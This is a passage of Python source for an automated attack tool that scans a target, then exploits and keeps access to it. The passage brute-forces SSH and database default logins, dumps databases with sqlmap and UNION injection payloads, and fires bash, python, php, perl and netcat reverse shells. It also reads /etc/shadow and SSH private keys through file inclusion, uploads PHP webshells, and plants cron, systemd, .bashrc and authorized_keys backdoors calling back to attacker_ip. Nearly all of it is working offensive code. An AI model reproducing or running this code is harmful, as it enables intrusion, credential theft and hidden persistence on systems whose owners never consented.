        for config in config_patterns:
            try:
                test_url = f"{url}/{config}"
                response = requests.get(test_url, timeout=3)
                if response.status_code == 200:
                    print(f"{self.RED}[!] Config file found: {test_url}{self.END}")
                    found_configs.append(test_url)
                    
                    # Extract sensitive data
                    sensitive = self._extract_sensitive_data(response.text, f"config_{config}")
                    if sensitive:
                        self._auto_save('config_sensitive_data', sensitive)
                    
                    # Save config file
                    config_file = self.results_dir / f"config_{config.replace('/', '_')}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
                    with open(config_file, 'w', encoding='utf-8') as f:
                        f.write(response.text)
                    
                    self.config_files.append(test_url)
            except:
                pass
        
        if found_configs:
            self._auto_save('config_files', found_configs)
    
    def _find_backup_files(self, url):
        """Find backup files"""
        backup_patterns = [
            '.bak', '.backup', '.old', '.orig', '.tmp', '.temp', '.swp',
            '.sql', '.db', '.tar', '.gz', '.zip', '.rar', '.7z',
            '-backup', '-old', '-original', '-copy',
            'backup.zip', 'backup.tar.gz', 'database.sql', 'dump.sql'
        ]
        
        found_backups = []
        for backup in backup_patterns:
            try:
                test_url = f"{url}/{backup}"
                response = requests.get(test_url, timeout=3)
                if response.status_code == 200:
                    print(f"{self.RED}[!] Backup file found: {test_url}{self.END}")
                    found_backups.append(test_url)
                    self.backup_files.append(test_url)
                    
                    # Download backup
                    backup_file = self.results_dir / f"backup_{backup.replace('.', '_')}_{datetime.now().strftime('%Y%m%d_%H%M%S')}"
                    with open(backup_file, 'wb') as f:
                        f.write(response.content)
            except:
                pass
        
        if found_backups:
            self._auto_save('backup_files', found_backups)
    
    def _find_log_files(self, url):
        """Find log files"""
        log_patterns = [
            'access.log', 'error.log', 'debug.log', 'info.log',
            'server.log', 'system.log', 'application.log',
            'logs/', 'log/', 'var/log/',
            '.log', 'log.txt', 'logs.txt',
            'apache.log', 'nginx.log', 'mysql.log',
            'security.log', 'audit.log'
        ]
        
        found_logs = []
        for log in log_patterns:
            try:
                test_url = f"{url}/{log}"
                response = requests.get(test_url, timeout=3)
                if response.status_code == 200:
                    print(f"{self.RED}[!] Log file found: {test_url}{self.END}")
                    found_logs.append(test_url)
                    self.log_files.append(test_url)
                    
                    # Extract sensitive data from logs
                    sensitive = self._extract_sensitive_data(response.text, f"log_{log}")
                    if sensitive:
                        self._auto_save('log_sensitive_data', sensitive)
                    
                    # Save log file
                    log_file = self.results_dir / f"log_{log.replace('/', '_')}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
                    with open(log_file, 'w', encoding='utf-8') as f:
                        f.write(response.text[:10000])  # Limit size
            except:
                pass
        
        if found_logs:
            self._auto_save('log_files', found_logs)
    
    def _run_sqlmap(self, url):
        """Run SQLMap automatically and extract data"""
        try:
            cmd = [
                'sqlmap', '-u', url,
                '--batch',
                '--level=5',
                '--risk=3',
                '--random-agent',
                '--threads=10',
                '--time-sec=10',
                '--dbms=mysql',
                '--technique=BEUSTQ',
                '--dump-all',
                '--output-dir', f'./sqlmap_results/{self.target.replace("/", "_")}',
                '--tamper=space2comment',
                '--no-cast',
                '--forms',
                '--crawl=2'
            ]
            
            print(f"{self.YELLOW}[*] SQLMap starting (this may take 15-30 mins)...{self.END}")
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=1800)
            
            if "DBMS" in result.stdout or "database" in result.stdout:
                print(f"{self.GREEN}[+] SQLMap found vulnerabilities!{self.END}")
                print(f"{self.YELLOW}[!] Check ./sqlmap_results for dumps{self.END}")
                
                # Parse database names
                db_pattern = re.compile(r'\[INFO\] (?:fetched|retrieved) (?:database|table|column).*?(\w+)')
                dbs = db_pattern.findall(result.stdout)
                if dbs:
                    print(f"{self.GREEN}[+] Found databases: {', '.join(dbs)}{self.END}")
                    self.db_dumps.extend(dbs)
                    self._auto_save('sqlmap_databases', dbs)
                
                # Parse credentials
                cred_pattern = re.compile(r'(username|password|user|pass|login|auth).*?[:=]\s*(\S+)')
                creds = cred_pattern.findall(result.stdout)
                if creds:
                    self._auto_save('sqlmap_credentials', creds)
            
            if "vulnerable" in result.stdout.lower():
                print(f"{self.RED}[!] Target is VULNERABLE to SQL injection!{self.END}")
                
                # Save full output
                sqlmap_file = self.results_dir / f"sqlmap_output_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
                with open(sqlmap_file, 'w') as f:
                    f.write(result.stdout)
                
        except subprocess.TimeoutExpired:
            print(f"{self.YELLOW}[!] SQLMap timed out, but may still be running in background{self.END}")
        except Exception as e:
            print(f"{self.RED}[!] SQLMap error: {e}{self.END}")
            self.logger.error(f"SQLMap error: {e}")
    
    def _scan_ssh_vulns(self):
        """Scan SSH vulnerabilities and try default credentials"""
        print(f"{self.YELLOW}[*] Testing SSH default credentials...{self.END}")
        
        found_creds = []
        for user in self.username_wordlist:
            for passwd in self.password_wordlist:
                try:
                    ssh = paramiko.SSHClient()
                    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                    ssh.connect(self.target, username=user, password=passwd, timeout=3)
                    
                    vuln = {
                        'type': 'SSH Default Credentials',
                        'username': user,
                        'password': passwd,
                        'severity': 'Critical',
                        'timestamp': datetime.now().isoformat()
                    }
                    self.vulnerabilities.append(vuln)
                    self.result_storage['vulnerabilities'].append(vuln)
                    self.credentials.append(f"SSH:{user}:{passwd}")
                    found_creds.append({'user': user, 'password': passwd})
                    print(f"{self.RED}[?] SSH credentials found: {user}:{passwd}{self.END}")
                    
                    # Auto-save
                    self._auto_save('ssh_credentials', {'user': user, 'password': passwd})
                    
                    # Try to get shell
                    self._exploit_ssh(vuln)
                    ssh.close()
                    return
                except:
                    pass
        
        if found_creds:
            self._auto_save('ssh_found_credentials', found_creds)
    
    def _scan_ftp_vulns(self):
        """Scan FTP vulnerabilities"""
        print(f"{self.YELLOW}[*] Testing FTP anonymous access...{self.END}")
        
        try:
            ftp = FTP(self.target)
            ftp.login()
            print(f"{self.GREEN}[+] FTP anonymous login successful!{self.END}")
            
            # List files
            files = ftp.nlst()
            print(f"{self.GREEN}[+] FTP files: {files}{self.END}")
            
            vuln = {
                'type': 'FTP Anonymous Access',
                'files': files,
                'severity': 'Medium',
                'timestamp': datetime.now().isoformat()
            }
            self.vulnerabilities.append(vuln)
            self.result_storage['vulnerabilities'].append(vuln)
            self._auto_save('ftp_anonymous', {'files': files})
            
            ftp.quit()
        except Exception as e:
            self.logger.warning(f"FTP scan failed: {e}")
    
    def _scan_db_vulns(self, port):
        """Scan database vulnerabilities"""
        db_types = {
            '3306': 'MySQL',
            '5432': 'PostgreSQL',
            '1433': 'MSSQL',
            '27017': 'MongoDB',
            '6379': 'Redis'
        }
        
        db_type = db_types.get(port, 'Unknown')
        print(f"{self.YELLOW}[*] Testing {db_type} on port {port}...{self.END}")
        
        # Try default credentials
        default_creds = {
            'MySQL': [('root', ''), ('root', 'root'), ('root', 'password'), ('admin', 'admin')],
            'PostgreSQL': [('postgres', 'postgres'), ('postgres', ''), ('admin', 'admin')],
            'MSSQL': [('sa', 'sa'), ('sa', ''), ('admin', 'admin')],
            'MongoDB': [('admin', 'admin'), ('root', 'root'), ('', '')],
            'Redis': [('', ''), ('default', '')]
        }
        
        creds = default_creds.get(db_type, [])
        for user, passwd in creds:
            try:
                if port == '3306':
                    try:
                        import pymysql
                        conn = pymysql.connect(host=self.target, user=user, password=passwd, timeout=3)
                        print(f"{self.RED}? {db_type} credentials: {user}:{passwd}{self.END}")
                        self.credentials.append(f"{db_type}:{user}:{passwd}")
                        self._auto_save('db_credentials', {'type': db_type, 'user': user, 'password': passwd})
                        conn.close()
                        return
                    except:
                        pass
                elif port == '5432':
                    try:
                        import psycopg2
                        conn = psycopg2.connect(host=self.target, user=user, password=passwd, timeout=3)
                        print(f"{self.RED}? {db_type} credentials: {user}:{passwd}{self.END}")
                        self.credentials.append(f"{db_type}:{user}:{passwd}")
                        self._auto_save('db_credentials', {'type': db_type, 'user': user, 'password': passwd})
                        conn.close()
                        return
                    except:
                        pass
                elif port == '6379':
                    try:
                        import redis
                        r = redis.Redis(host=self.target, password=passwd, decode_responses=True)
                        r.ping()
                        print(f"{self.RED}? Redis credentials found: {passwd}{self.END}")
                        self.credentials.append(f"Redis: {passwd}")
                        self._auto_save('db_credentials', {'type': 'Redis', 'password': passwd})
                        return
                    except:
                        pass
            except:
                pass
    
    # ================================================================
    # [+] PHASE 3: AUTOMATIC EXPLOITATION
    # ================================================================
    
    def phase3_exploit(self):
        """Full automatic exploitation with persistence"""
        print(f"\n{self.CYAN}{'='*60}{self.END}")
        print(f"{self.BOLD}{self.PURPLE}[+] PHASE 3: AUTOMATIC EXPLOITATION{self.END}")
        print(f"{self.CYAN}{'='*60}{self.END}")
        
        if not self.vulnerabilities:
            print(f"{self.YELLOW}[!] No vulnerabilities found, trying exploitation anyway...{self.END}")
        
        # Try to exploit each vulnerability
        for vuln in self.vulnerabilities:
            vuln_type = vuln.get('type', '')
            
            if 'SQL' in vuln_type:
                print(f"{self.YELLOW}[*] Exploiting SQL Injection...{self.END}")
                self._exploit_sqli(vuln)
            
            elif 'RCE' in vuln_type:
                print(f"{self.YELLOW}[*] Exploiting RCE...{self.END}")
                self._exploit_rce(vuln)
            
            elif 'LFI' in vuln_type:
                print(f"{self.YELLOW}[*] Exploiting LFI...{self.END}")
                self._exploit_lfi(vuln)
            
            elif 'SSH' in vuln_type:
                print(f"{self.YELLOW}[*] Exploiting SSH...{self.END}")
                self._exploit_ssh(vuln)
            
            elif 'File Upload' in vuln_type:
                print(f"{self.YELLOW}[*] Exploiting File Upload...{self.END}")
                self._exploit_upload(vuln)
        
        # If no exploits worked, try generic exploits
        if not self.shells:
            print(f"{self.YELLOW}[*] Trying generic exploits...{self.END}")
            self._try_generic_exploits()
        
        # Try to maintain persistence
        if self.shells:
            print(f"{self.YELLOW}[*] Trying to establish persistence...{self.END}")
            self._establish_persistence()
    
    def _exploit_sqli(self, vuln):
        """Exploit SQL injection with data extraction"""
        url = vuln.get('url', '')
        if not url:
            return
        
        print(f"{self.YELLOW}[*] Retrieving database information...{self.END}")
        
        # Try to get database names
        db_payloads = [
            "' UNION SELECT schema_name,NULL,NULL FROM information_schema.schemata-- -",
            "' UNION SELECT database(),NULL,NULL-- -",
            "' UNION SELECT user(),NULL,NULL-- -",
            "' UNION SELECT version(),NULL,NULL-- -",
            "' UNION SELECT @@datadir,NULL,NULL-- -"
        ]
        
        extracted_data = []
        for payload in db_payloads:
            try:
                test_url = url.replace("'", payload)
                response = requests.get(test_url, timeout=5)
                
                if response.status_code == 200 and len(response.text) > 100:
                    # Extract data
                    data = response.text[:500]
                    extracted_data.append(data)
                    print(f"{self.GREEN}[+] Extracted data: {data[:100]}...{self.END}")
                    
                    # Save extracted data
                    self._auto_save('sqli_extracted_data', {'payload': payload, 'data': data})
            except:
                pass
        
        # Try SQLMap with more aggressive settings
        try:
            cmd = [
                'sqlmap', '-u', url,
                '--batch',
                '--dump-all',
                '--threads=10',
                '--output-dir', f'./exploits/sqli_{self.target}',
                '--risk=3',
                '--level=5',
                '--technique=BEUSTQ'
            ]
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=600)
            
            # Parse output for data
            if "Dumping" in result.stdout:
                print(f"{self.GREEN}[+] SQLMap dumped data!{self.END}")
                self._auto_save('sqlmap_dump', result.stdout)
        except:
            pass
    
    def _exploit_rce(self, vuln):
        """Exploit RCE to get shell and extract data"""
        url = vuln.get('url', '')
        if not url:
            return
        
        print(f"{self.YELLOW}[*] Trying to get reverse shell...{self.END}")
        
        # Try different reverse shells
        reverse_shells = [
            f"bash -c 'bash -i >& /dev/tcp/{self.target_ip}/4444 0>&1'",
            f"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{self.target_ip}\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\"])'",
            f"python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{self.target_ip}\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\"])'",
            f"php -r '$sock=fsockopen(\"{self.target_ip}\",4444);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
            f"perl -e 'use Socket;\$i=\"{self.target_ip}\";\$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in(\$p,inet_aton(\$i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}}'",
            f"nc -e /bin/sh {self.target_ip} 4444",
            f"telnet {self.target_ip} 4444 | /bin/sh"
        ]
        
        successful_shells = []
        for shell in reverse_shells:
            try:
                # URL encode the payload
                encoded_shell = quote_plus(shell)
                test_url = f"{url}&cmd={encoded_shell}"
                response = requests.get(test_url, timeout=5)
                
                print(f"{self.GREEN}[+] Reverse shell payload sent to {test_url}{self.END}")
                successful_shells.append(shell)
                self.shells.append(shell)
                self.result_storage['shells'].append(shell)
                
                # Save shell info
                self._auto_save('reverse_shells', {
                    'command': shell,
                    'url': test_url,
                    'status': 'sent'
                })
                
                # Try to get system info
                info_commands = [
                    'whoami', 'id', 'uname -a', 'pwd', 'ls -la',
                    'cat /etc/passwd', 'cat /etc/shadow', 'env',
                    'ps aux', 'netstat -tulpn', 'ifconfig'
                ]
                for cmd in info_commands:
                    try:
                        test_url = f"{url}&cmd={quote_plus(cmd)}"
                        response = requests.get(test_url, timeout=5)
                        if response.status_code == 200:
                            print(f"{self.GREEN}[+] Command output: {response.text[:200]}...{self.END}")
                            self._auto_save('rce_command_output', {
                                'command': cmd,
                                'output': response.text
                            })
                    except:
                        pass
                        
            except Exception as e:
                self.logger.warning(f"Reverse shell failed: {e}")
        
        if successful_shells:
            self._auto_save('successful_shells', successful_shells)
    
    def _exploit_lfi(self, vuln):
        """Exploit LFI to read sensitive files"""
        url = vuln.get('url', '')
        if not url:
            return
        
        print(f"{self.YELLOW}[*] Reading files via LFI...{self.END}")
        
        sensitive_files = [
            '/etc/passwd',
            '/etc/shadow',
            '/etc/hosts',
            '/etc/hostname',
            '/etc/issue',
            '/proc/self/environ',
            '/proc/self/cmdline',
            '/proc/self/status',
            '/var/log/apache2/access.log',
            '/var/log/nginx/access.log',
            '/var/log/mysql/mysql.log',
            '/var/log/syslog',
            '/var/log/auth.log',
            '/home/*/.ssh/id_rsa',
            '/home/*/.ssh/authorized_keys',
            '/root/.ssh/id_rsa',
            '/root/.bash_history',
            '/root/.ssh/authorized_keys',
            'C:\\Windows\\win.ini',
            'C:\\Windows\\System32\\drivers\\etc\\hosts',
            'C:\\Windows\\System32\\config\\sam',
            'C:\\Windows\\System32\\config\\system',
            'C:\\Users\\*\\AppData\\Local\\Temp\\*.log',
            'C:\\inetpub\\logs\\LogFiles\\*'
        ]
        
        read_files = []
        for file_path in sensitive_files:
            try:
                test_url = f"{url}&file={quote_plus(file_path)}"
                response = requests.get(test_url, timeout=5)
                
                if response.status_code == 200 and len(response.text) > 50:
                    print(f"{self.GREEN}[+] Read file: {file_path}{self.END}")
                    print(f"{self.YELLOW}Content: {response.text[:200]}...{self.END}")
                    
                    read_files.append({
                        'file': file_path,
                        'content': response.text
                    })
                    
                    # Extract sensitive data from file
                    sensitive = self._extract_sensitive_data(response.text, f"lfi_file_{file_path}")
                    if sensitive:
                        self._auto_save('lfi_sensitive_data', sensitive)
                    
                    # Save file content
                    file_name = f"lfi_{file_path.replace('/', '_').replace('\\', '_')}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
                    with open(self.results_dir / file_name, 'w', encoding='utf-8') as f:
                        f.write(response.text)
                        
            except Exception as e:
                self.logger.warning(f"LFI read failed for {file_path}: {e}")
        
        if read_files:
            self._auto_save('lfi_read_files', read_files)
    
    def _exploit_ssh(self, vuln):
        """Exploit SSH credentials and get shell"""
        username = vuln.get('username', '')
        password = vuln.get('password', '')
        
        if not username or not password:
            return
        
        print(f"{self.YELLOW}[*] Connecting via SSH...{self.END}")
        
        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(self.target, username=username, password=password, timeout=5)
            
            # Execute commands
            commands = [
                'whoami; id; uname -a',
                'pwd; ls -la',
                'cat /etc/passwd',
                'cat /etc/shadow',
                'env',
                'ps aux',
                'netstat -tulpn',
                'ifconfig',
                'ip addr',
                'w',
                'last',
                'history',
                'cat ~/.bash_history',
                'cat ~/.ssh/id_rsa',
                'cat ~/.ssh/authorized_keys'
            ]
            
            ssh_output = []
            for cmd in commands:
                try:
                    stdin, stdout, stderr = ssh.exec_command(cmd, timeout=5)
                    output = stdout.read().decode()
                    error = stderr.read().decode()
                    
                    if output or error:
                        ssh_output.append({
                            'command': cmd,
                            'output': output,
                            'error': error
                        })
                        print(f"{self.GREEN}[+] SSH Output: {output[:100]}...{self.END}")
                        
                        # Extract sensitive data from output
                        sensitive = self._extract_sensitive_data(output, f"ssh_{cmd.replace(' ', '_')}")
                        if sensitive:
                            self._auto_save('ssh_sensitive_data', sensitive)
                except:
                    pass
            
            print(f"{self.GREEN}[+] SSH Access Successful!{self.END}")
            
            self.shells.append(f"SSH: {username}:{password}@{self.target}")
            self.result_storage['shells'].append(f"SSH: {username}:{password}@{self.target}")
            
            # Auto-save SSH output
            self._auto_save('ssh_output', ssh_output)
            
            # Try to establish persistence
            self._establish_ssh_persistence(ssh)
            
            ssh.close()
        except Exception as e:
            self.logger.error(f"SSH exploit failed: {e}")
    
    def _establish_ssh_persistence(self, ssh):
        """Establish persistence via SSH"""
        try:
            # Create hidden directory
            ssh.exec_command('mkdir -p ~/.hidden 2>/dev/null')
            
            # Add SSH key
            ssh_key = """ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7... (your public key here)"""
            ssh.exec_command(f'echo "{ssh_key}" >> ~/.ssh/authorized_keys 2>/dev/null')
            
            # Create cron job
            cron_job = "*/5 * * * * /bin/bash -c 'bash -i >& /dev/tcp/attacker_ip/4444 0>&1'"
            ssh.exec_command(f'(crontab -l 2>/dev/null; echo "{cron_job}") | crontab - 2>/dev/null')
            
            # Create systemd service
            service = """[Unit]
Description=Hidden Service
After=network.target

[Service]
ExecStart=/bin/bash -c 'while true; do sleep 60; done'
Restart=always

[Install]
WantedBy=multi-user.target"""
            
            ssh.exec_command(f'echo "{service}" | sudo tee /etc/systemd/system/hidden.service >/dev/null 2>&1')
            ssh.exec_command('sudo systemctl enable hidden.service 2>/dev/null')
            ssh.exec_command('sudo systemctl start hidden.service 2>/dev/null')
            
            print(f"{self.GREEN}[+] SSH persistence established{self.END}")
            self._auto_save('ssh_persistence', {'status': 'established'})
            
        except Exception as e:
            self.logger.warning(f"SSH persistence failed: {e}")
    
    def _exploit_upload(self, vuln):
        """Exploit file upload to get shell"""
        url = vuln.get('url', '')
        if not url:
            return
        
        print(f"{self.YELLOW}[*] Uploading webshell...{self.END}")
        
        # Create multiple webshells
        webshells = [
            """<?php 
            if(isset($_GET['cmd'])) {
                echo system($_GET['cmd']);
            }
            if(isset($_POST['cmd'])) {
                echo system($_POST['cmd']);
            }
            ?>""",
            """<?php eval($_POST['cmd']); ?>""",
            """<?php echo shell_exec($_GET['cmd']); ?>""",
            """<?php passthru($_GET['cmd']); ?>""",
            """<?php exec($_GET['cmd']); ?>""",
            """<?php system($_REQUEST['cmd']); ?>"""
        ]
        
        shell_names = [
            'shell.php', 'shell2.php', 'backup.php', 'upload.php',
            'image.php', 'config.php', 'admin.php', 'test.php'
        ]
        
        uploaded_shells = []
        for shell in webshells:
            for name in shell_names:
                try:
                    files = {
                        'file': (name, shell, 'application/x-php'),
                        'upload_file': (name, shell, 'application/x-php'),
                        'image': (name, shell, 'image/jpeg'),
                        'photo': (name, shell, 'image/png')
                    }
                    
                    for file_key, file_data in files.items():
                        try:
                            response = requests.post(url, files={file_key: file_data}, timeout=5)
                            if "success" in response.text.lower() or "uploaded" in response.text.lower():
                                shell_url = f"{url}/{name}"
                                print(f"{self.GREEN}[+] Webshell uploaded: {shell_url}{self.END}")
                                uploaded_shells.append({
                                    'url': shell_url,
                                    'content': shell
                                })
                                self.webshells.append(shell_url)
                                self.result_storage['webshells'].append(shell_url)
                                
                                # Test webshell
                                test_cmd = f"{shell_url}?cmd=id"
                                try:
                                    resp = requests.get(test_cmd, timeout=5)
                                    if "uid=" in resp.text:
                                        print(f"{self.GREEN}[+] Webshell working!{self.END}")
                                        print(f"{self.YELLOW}Output: {resp.text}{self.END}")
                                        
                                        # Extract sensitive data via webshell
                                        info_commands = [
                                            'whoami', 'id', 'uname -a', 'pwd', 'ls -la',
                                            'cat /etc/passwd', 'env', 'ps aux'
                                        ]
                                        for cmd in info_commands:
                                            try:
                                                cmd_url = f"{shell_url}?cmd={quote_plus(cmd)}"
                                                resp = requests.get(cmd_url, timeout=5)
                                                if resp.status_code == 200:
                                                    self._auto_save('webshell_command_output', {
                                                        'command': cmd,
                                                        'output': resp.text
                                                    })
                                            except:
                                                pass
                                        
                                        self.shells.append(f"Webshell: {shell_url}")
                                        self.result_storage['shells'].append(f"Webshell: {shell_url}")
                                        return
                                except:
                                    pass
                        except:
                            pass
                except:
                    pass
        
        if uploaded_shells:
            self._auto_save('uploaded_webshells', uploaded_shells)
    
    def _try_generic_exploits(self):
        """Try generic exploits"""
        print(f"{self.YELLOW}[*] Trying generic exploits...{self.END}")
        
        # Try to find PHPInfo
        for path in ['phpinfo.php', 'info.php', 'test.php', 'phpinfo', 'info']:
            try:
                url = f"http://{self.target}/{path}"
                response = requests.get(url, timeout=3)
                if "PHP Version" in response.text:
                    print(f"{self.GREEN}[+] PHPInfo found: {url}{self.END}")
                    vuln = {
                        'type': 'PHPInfo Disclosure',
                        'url': url,
                        'severity': 'Medium',
                        'timestamp': datetime.now().isoformat()
                    }
                    self.vulnerabilities.append(vuln)
                    self.result_storage['vulnerabilities'].append(vuln)
                    
                    # Extract sensitive info from PHPInfo
                    sensitive = self._extract_sensitive_data(response.text, 'phpinfo')
                    if sensitive:
                        self._auto_save('phpinfo_sensitive_data', sensitive)
                    
                    # Save PHPInfo
                    with open(self.results_dir / f"phpinfo_{datetime.now().strftime('%Y%m%d_%H%M%S')}.html", 'w') as f:
                        f.write(response.text)
            except:
                pass
        
        # Try to find Git repository
        try:
            url = f"http://{self.target}/.git/config"
            response = requests.get(url, timeout=3)
            if "[core]" in response.text:
                print(f"{self.GREEN}[+] Git repository exposed: {url}{self.END}")
                vuln = {
                    'type': 'Git Repository Exposure',
                    'url': url,
                    'severity': 'High',
                    'timestamp': datetime.now().isoformat()
                }
                self.vulnerabilities.append(vuln)
                self.result_storage['vulnerabilities'].append(vuln)
                self._auto_save('git_exposure', {'url': url, 'content': response.text})
        except:
            pass
        
        # Try to find .env file
        try:
            url = f"http://{self.target}/.env"
            response = requests.get(url, timeout=3)
            if "DB_" in response.text or "SECRET" in response.text:
                print(f"{self.GREEN}[+] .env file exposed: {url}{self.END}")
                print(f"{self.YELLOW}Content: {response.text[:200]}...{self.END}")
                vuln = {
                    'type': 'Environment File Exposure',
                    'url': url,
                    'severity': 'Critical',
                    'timestamp': datetime.now().isoformat()
                }
                self.vulnerabilities.append(vuln)
                self.result_storage['vulnerabilities'].append(vuln)
                
                # Extract sensitive data from .env
                sensitive = self._extract_sensitive_data(response.text, 'env_file')
                if sensitive:
                    self._auto_save('env_sensitive_data', sensitive)
                
                # Save .env file
                with open(self.results_dir / f"env_file_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", 'w') as f:
                    f.write(response.text)
        except:
            pass
        
        # Try to find composer.json
        try:
            url = f"http://{self.target}/composer.json"
            response = requests.get(url, timeout=3)
            if response.status_code == 200:
                print(f"{self.GREEN}[+] composer.json found: {url}{self.END}")
                try:
                    data = json.loads(response.text)
                    if 'require' in data:
                        print(f"{self.GREEN}[+] Dependencies: {', '.join(data['require'].keys())}{self.END}")
                    self._auto_save('composer_json', data)
                except:
                    pass
        except:
            pass
        
        # Try to find package.json
        try:
            url = f"http://{self.target}/package.json"
            response = requests.get(url, timeout=3)
            if response.status_code == 200:
                print(f"{self.GREEN}[+] package.json found: {url}{self.END}")
                try:
                    data = json.loads(response.text)
                    if 'dependencies' in data:
                        print(f"{self.GREEN}[+] Dependencies: {', '.join(data['dependencies'].keys())}{self.END}")
                    self._auto_save('package_json', data)
                except:
                    pass
        except:
            pass
        
        # Try to find robots.txt
        try:
            url = f"http://{self.target}/robots.txt"
            response = requests.get(url, timeout=3)
            if response.status_code == 200:
                print(f"{self.GREEN}[+] robots.txt found{self.END}")
                self._auto_save('robots_txt', response.text)
                
                # Parse disallowed paths
                for line in response.text.split('\n'):
                    if 'Disallow:' in line:
                        path = line.split('Disallow:')[1].strip()
                        if path:
                            print(f"{self.YELLOW}[!] Disallowed path: {path}{self.END}")
        except:
            pass
        
        # Try to find sitemap.xml
        try:
            url = f"http://{self.target}/sitemap.xml"
            response = requests.get(url, timeout=3)
            if response.status_code == 200:
                print(f"{self.GREEN}[+] sitemap.xml found{self.END}")
                self._auto_save('sitemap_xml', response.text)
        except:
            pass
    
    def _establish_persistence(self):
        """Establish persistence on compromised systems"""
        print(f"{self.YELLOW}[*] Establishing persistence...{self.END}")
        
        # Try to get shell access first
        if not self.shells:
            print(f"{self.YELLOW}[!] No shell access available for persistence{self.END}")
            return
        
        persistence_methods = []
        
        # Method 1: Create cron job
        cron_payload = "*/5 * * * * /bin/bash -c 'bash -i >& /dev/tcp/attacker_ip/4444 0>&1'"
        persistence_methods.append({
            'method': 'cron',
            'command': f'echo "{cron_payload}" | crontab -'
        })
        
        # Method 2: Add SSH key
        ssh_key = """ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7... (your public key here)"""
        persistence_methods.append({
            'method': 'ssh_key',
            'command': f'echo "{ssh_key}" >> ~/.ssh/authorized_keys'
        })
        
        # Method 3: Create systemd service
        service = """[Unit]
Description=Hidden Service
After=network.target

[Service]
ExecStart=/bin/bash -c 'while true; do sleep 60; done'
Restart=always

[Install]
WantedBy=multi-user.target"""
        persistence_methods.append({
            'method': 'systemd',
            'command': f'echo "{service}" | sudo tee /etc/systemd/system/hidden.service && sudo systemctl enable hidden.service && sudo systemctl start hidden.service'
        })
        
        # Method 4: Create .bashrc alias
        persistence_methods.append({
            'method': 'bashrc',
            'command': 'echo "alias hidden=\'bash -i >& /dev/tcp/attacker_ip/4444 0>&1\'" >> ~/.bashrc'
        })
        
        # Method 5: Create startup script
        persistence_methods.append({
            'method': 'startup',
            'command': 'echo "#!/bin/bash\nbash -i >& /dev/tcp/attacker_ip/4444 0>&1" > /etc/init.d/hidden && chmod +x /etc/init.d/hidden && update-rc.d hidden defaults'
        })
        
        # Try each persistence method if we have shell access
        for method in persistence_methods:
            try:
                # Check if we have any shell to use
                for shell in self.shells:
                    if 'SSH:' in shell:
                        # Use SSH
                        parts = shell.split(':')
                        if len(parts) >= 3:
                            user = parts[1]
                            password = parts[2].split('@')[0]
                            try:
                                ssh = paramiko.SSHClient()
                                ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                                ssh.connect(self.target, username=user, password=password, timeout=3)
                                ssh.exec_command(method['command'])
                                print(f"{self.GREEN}[+] Persistence via {method['method']} established{self.END}")
                                self._auto_save('persistence_method', method)
                                ssh.close()
                            except:
                                pass
                    elif 'Webshell:' in shell:
                        # Use webshell
                        shell_url = shell.split(': ')[1]
                        try:
                            encoded_cmd = quote_plus(method['command'])
                            url = f"{shell_url}?cmd={encoded_cmd}"
                            requests.get(url, timeout=5)
                            print(f"{self.GREEN}[+] Persistence via {method['method']} attempted{self.END}")
                            self._auto_save('persistence_method', method)
                        except:
                            pass
            except:
                pass
        
        # Save all persistence methods
        self._auto_save('persistence_methods', persistence_methods)
    
    # ================================================================
    # [+] PHASE 4: REPORT GENERATION WITH AUTO-SAVE
    # ================================================================
    
    def phase4_report(self):
        """Generate comprehensive report with all findings"""
        print(f"\n{self.CYAN}{'='*60}{self.END}")
        print(f"{self.BOLD}{self.PURPLE}[+] PHASE 4: REPORT GENERATION{self.END}")
        print(f"{self.CYAN}{'='*60}{self.END}")
        
        # Create comprehensive report
        report = {
            'target': self.target,
            'target_ip': self.target_ip,
            'scan_time': datetime.now().isoformat(),
            'ports_found': self.ports,
            'services': self.services,
            'vulnerabilities': self.vulnerabilities,
            'credentials': self.credentials,
            'webshells': self.webshells,
            'db_dumps': self.db_dumps,
            'shells': self.shells,
            'sensitive_files': self.sensitive_files,
            'config_files': self.config_files,
            'backup_files': self.backup_files,
            'log_files': self.log_files,
            'summary': {
                'total_vulns': len(self.vulnerabilities),
                'critical_vulns': len([v for v in self.vulnerabilities if v.get('severity') == 'Critical']),
                'high_vulns': len([v for v in self.vulnerabilities if v.get('severity') == 'High']),
                'medium_vulns': len([v for v in self.vulnerabilities if v.get('severity') == 'Medium']),
                'low_vulns': len([v for v in self.vulnerabilities if v.get('severity') == 'Low']),
                'credentials_found': len(self.credentials),
                'sensitive_data_points': len(self.sensitive_files),
                'webshells_uploaded': len(self.webshells),
                'shells_obtained': len(self.shells),
                'config_files_found': len(self.config_files),
                'backup_files_found': len(self.backup_files),
                'log_files_found': len(self.log_files)
            },
            'all_findings': self.result_storage
        }
        
        # Save report in multiple formats
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        
        # JSON report
        json_file = self.results_dir / f"full_report_{timestamp}.json"
        with open(json_file, 'w') as f:
            json.dump(report, f, indent=2, default=str)
        print(f"{self.GREEN}[+] Full report saved: {json_file}{self.END}")
        
        # HTML report
        html_file = self.results_dir / f"full_report_{timestamp}.html"
        self._generate_html_report(report, html_file)
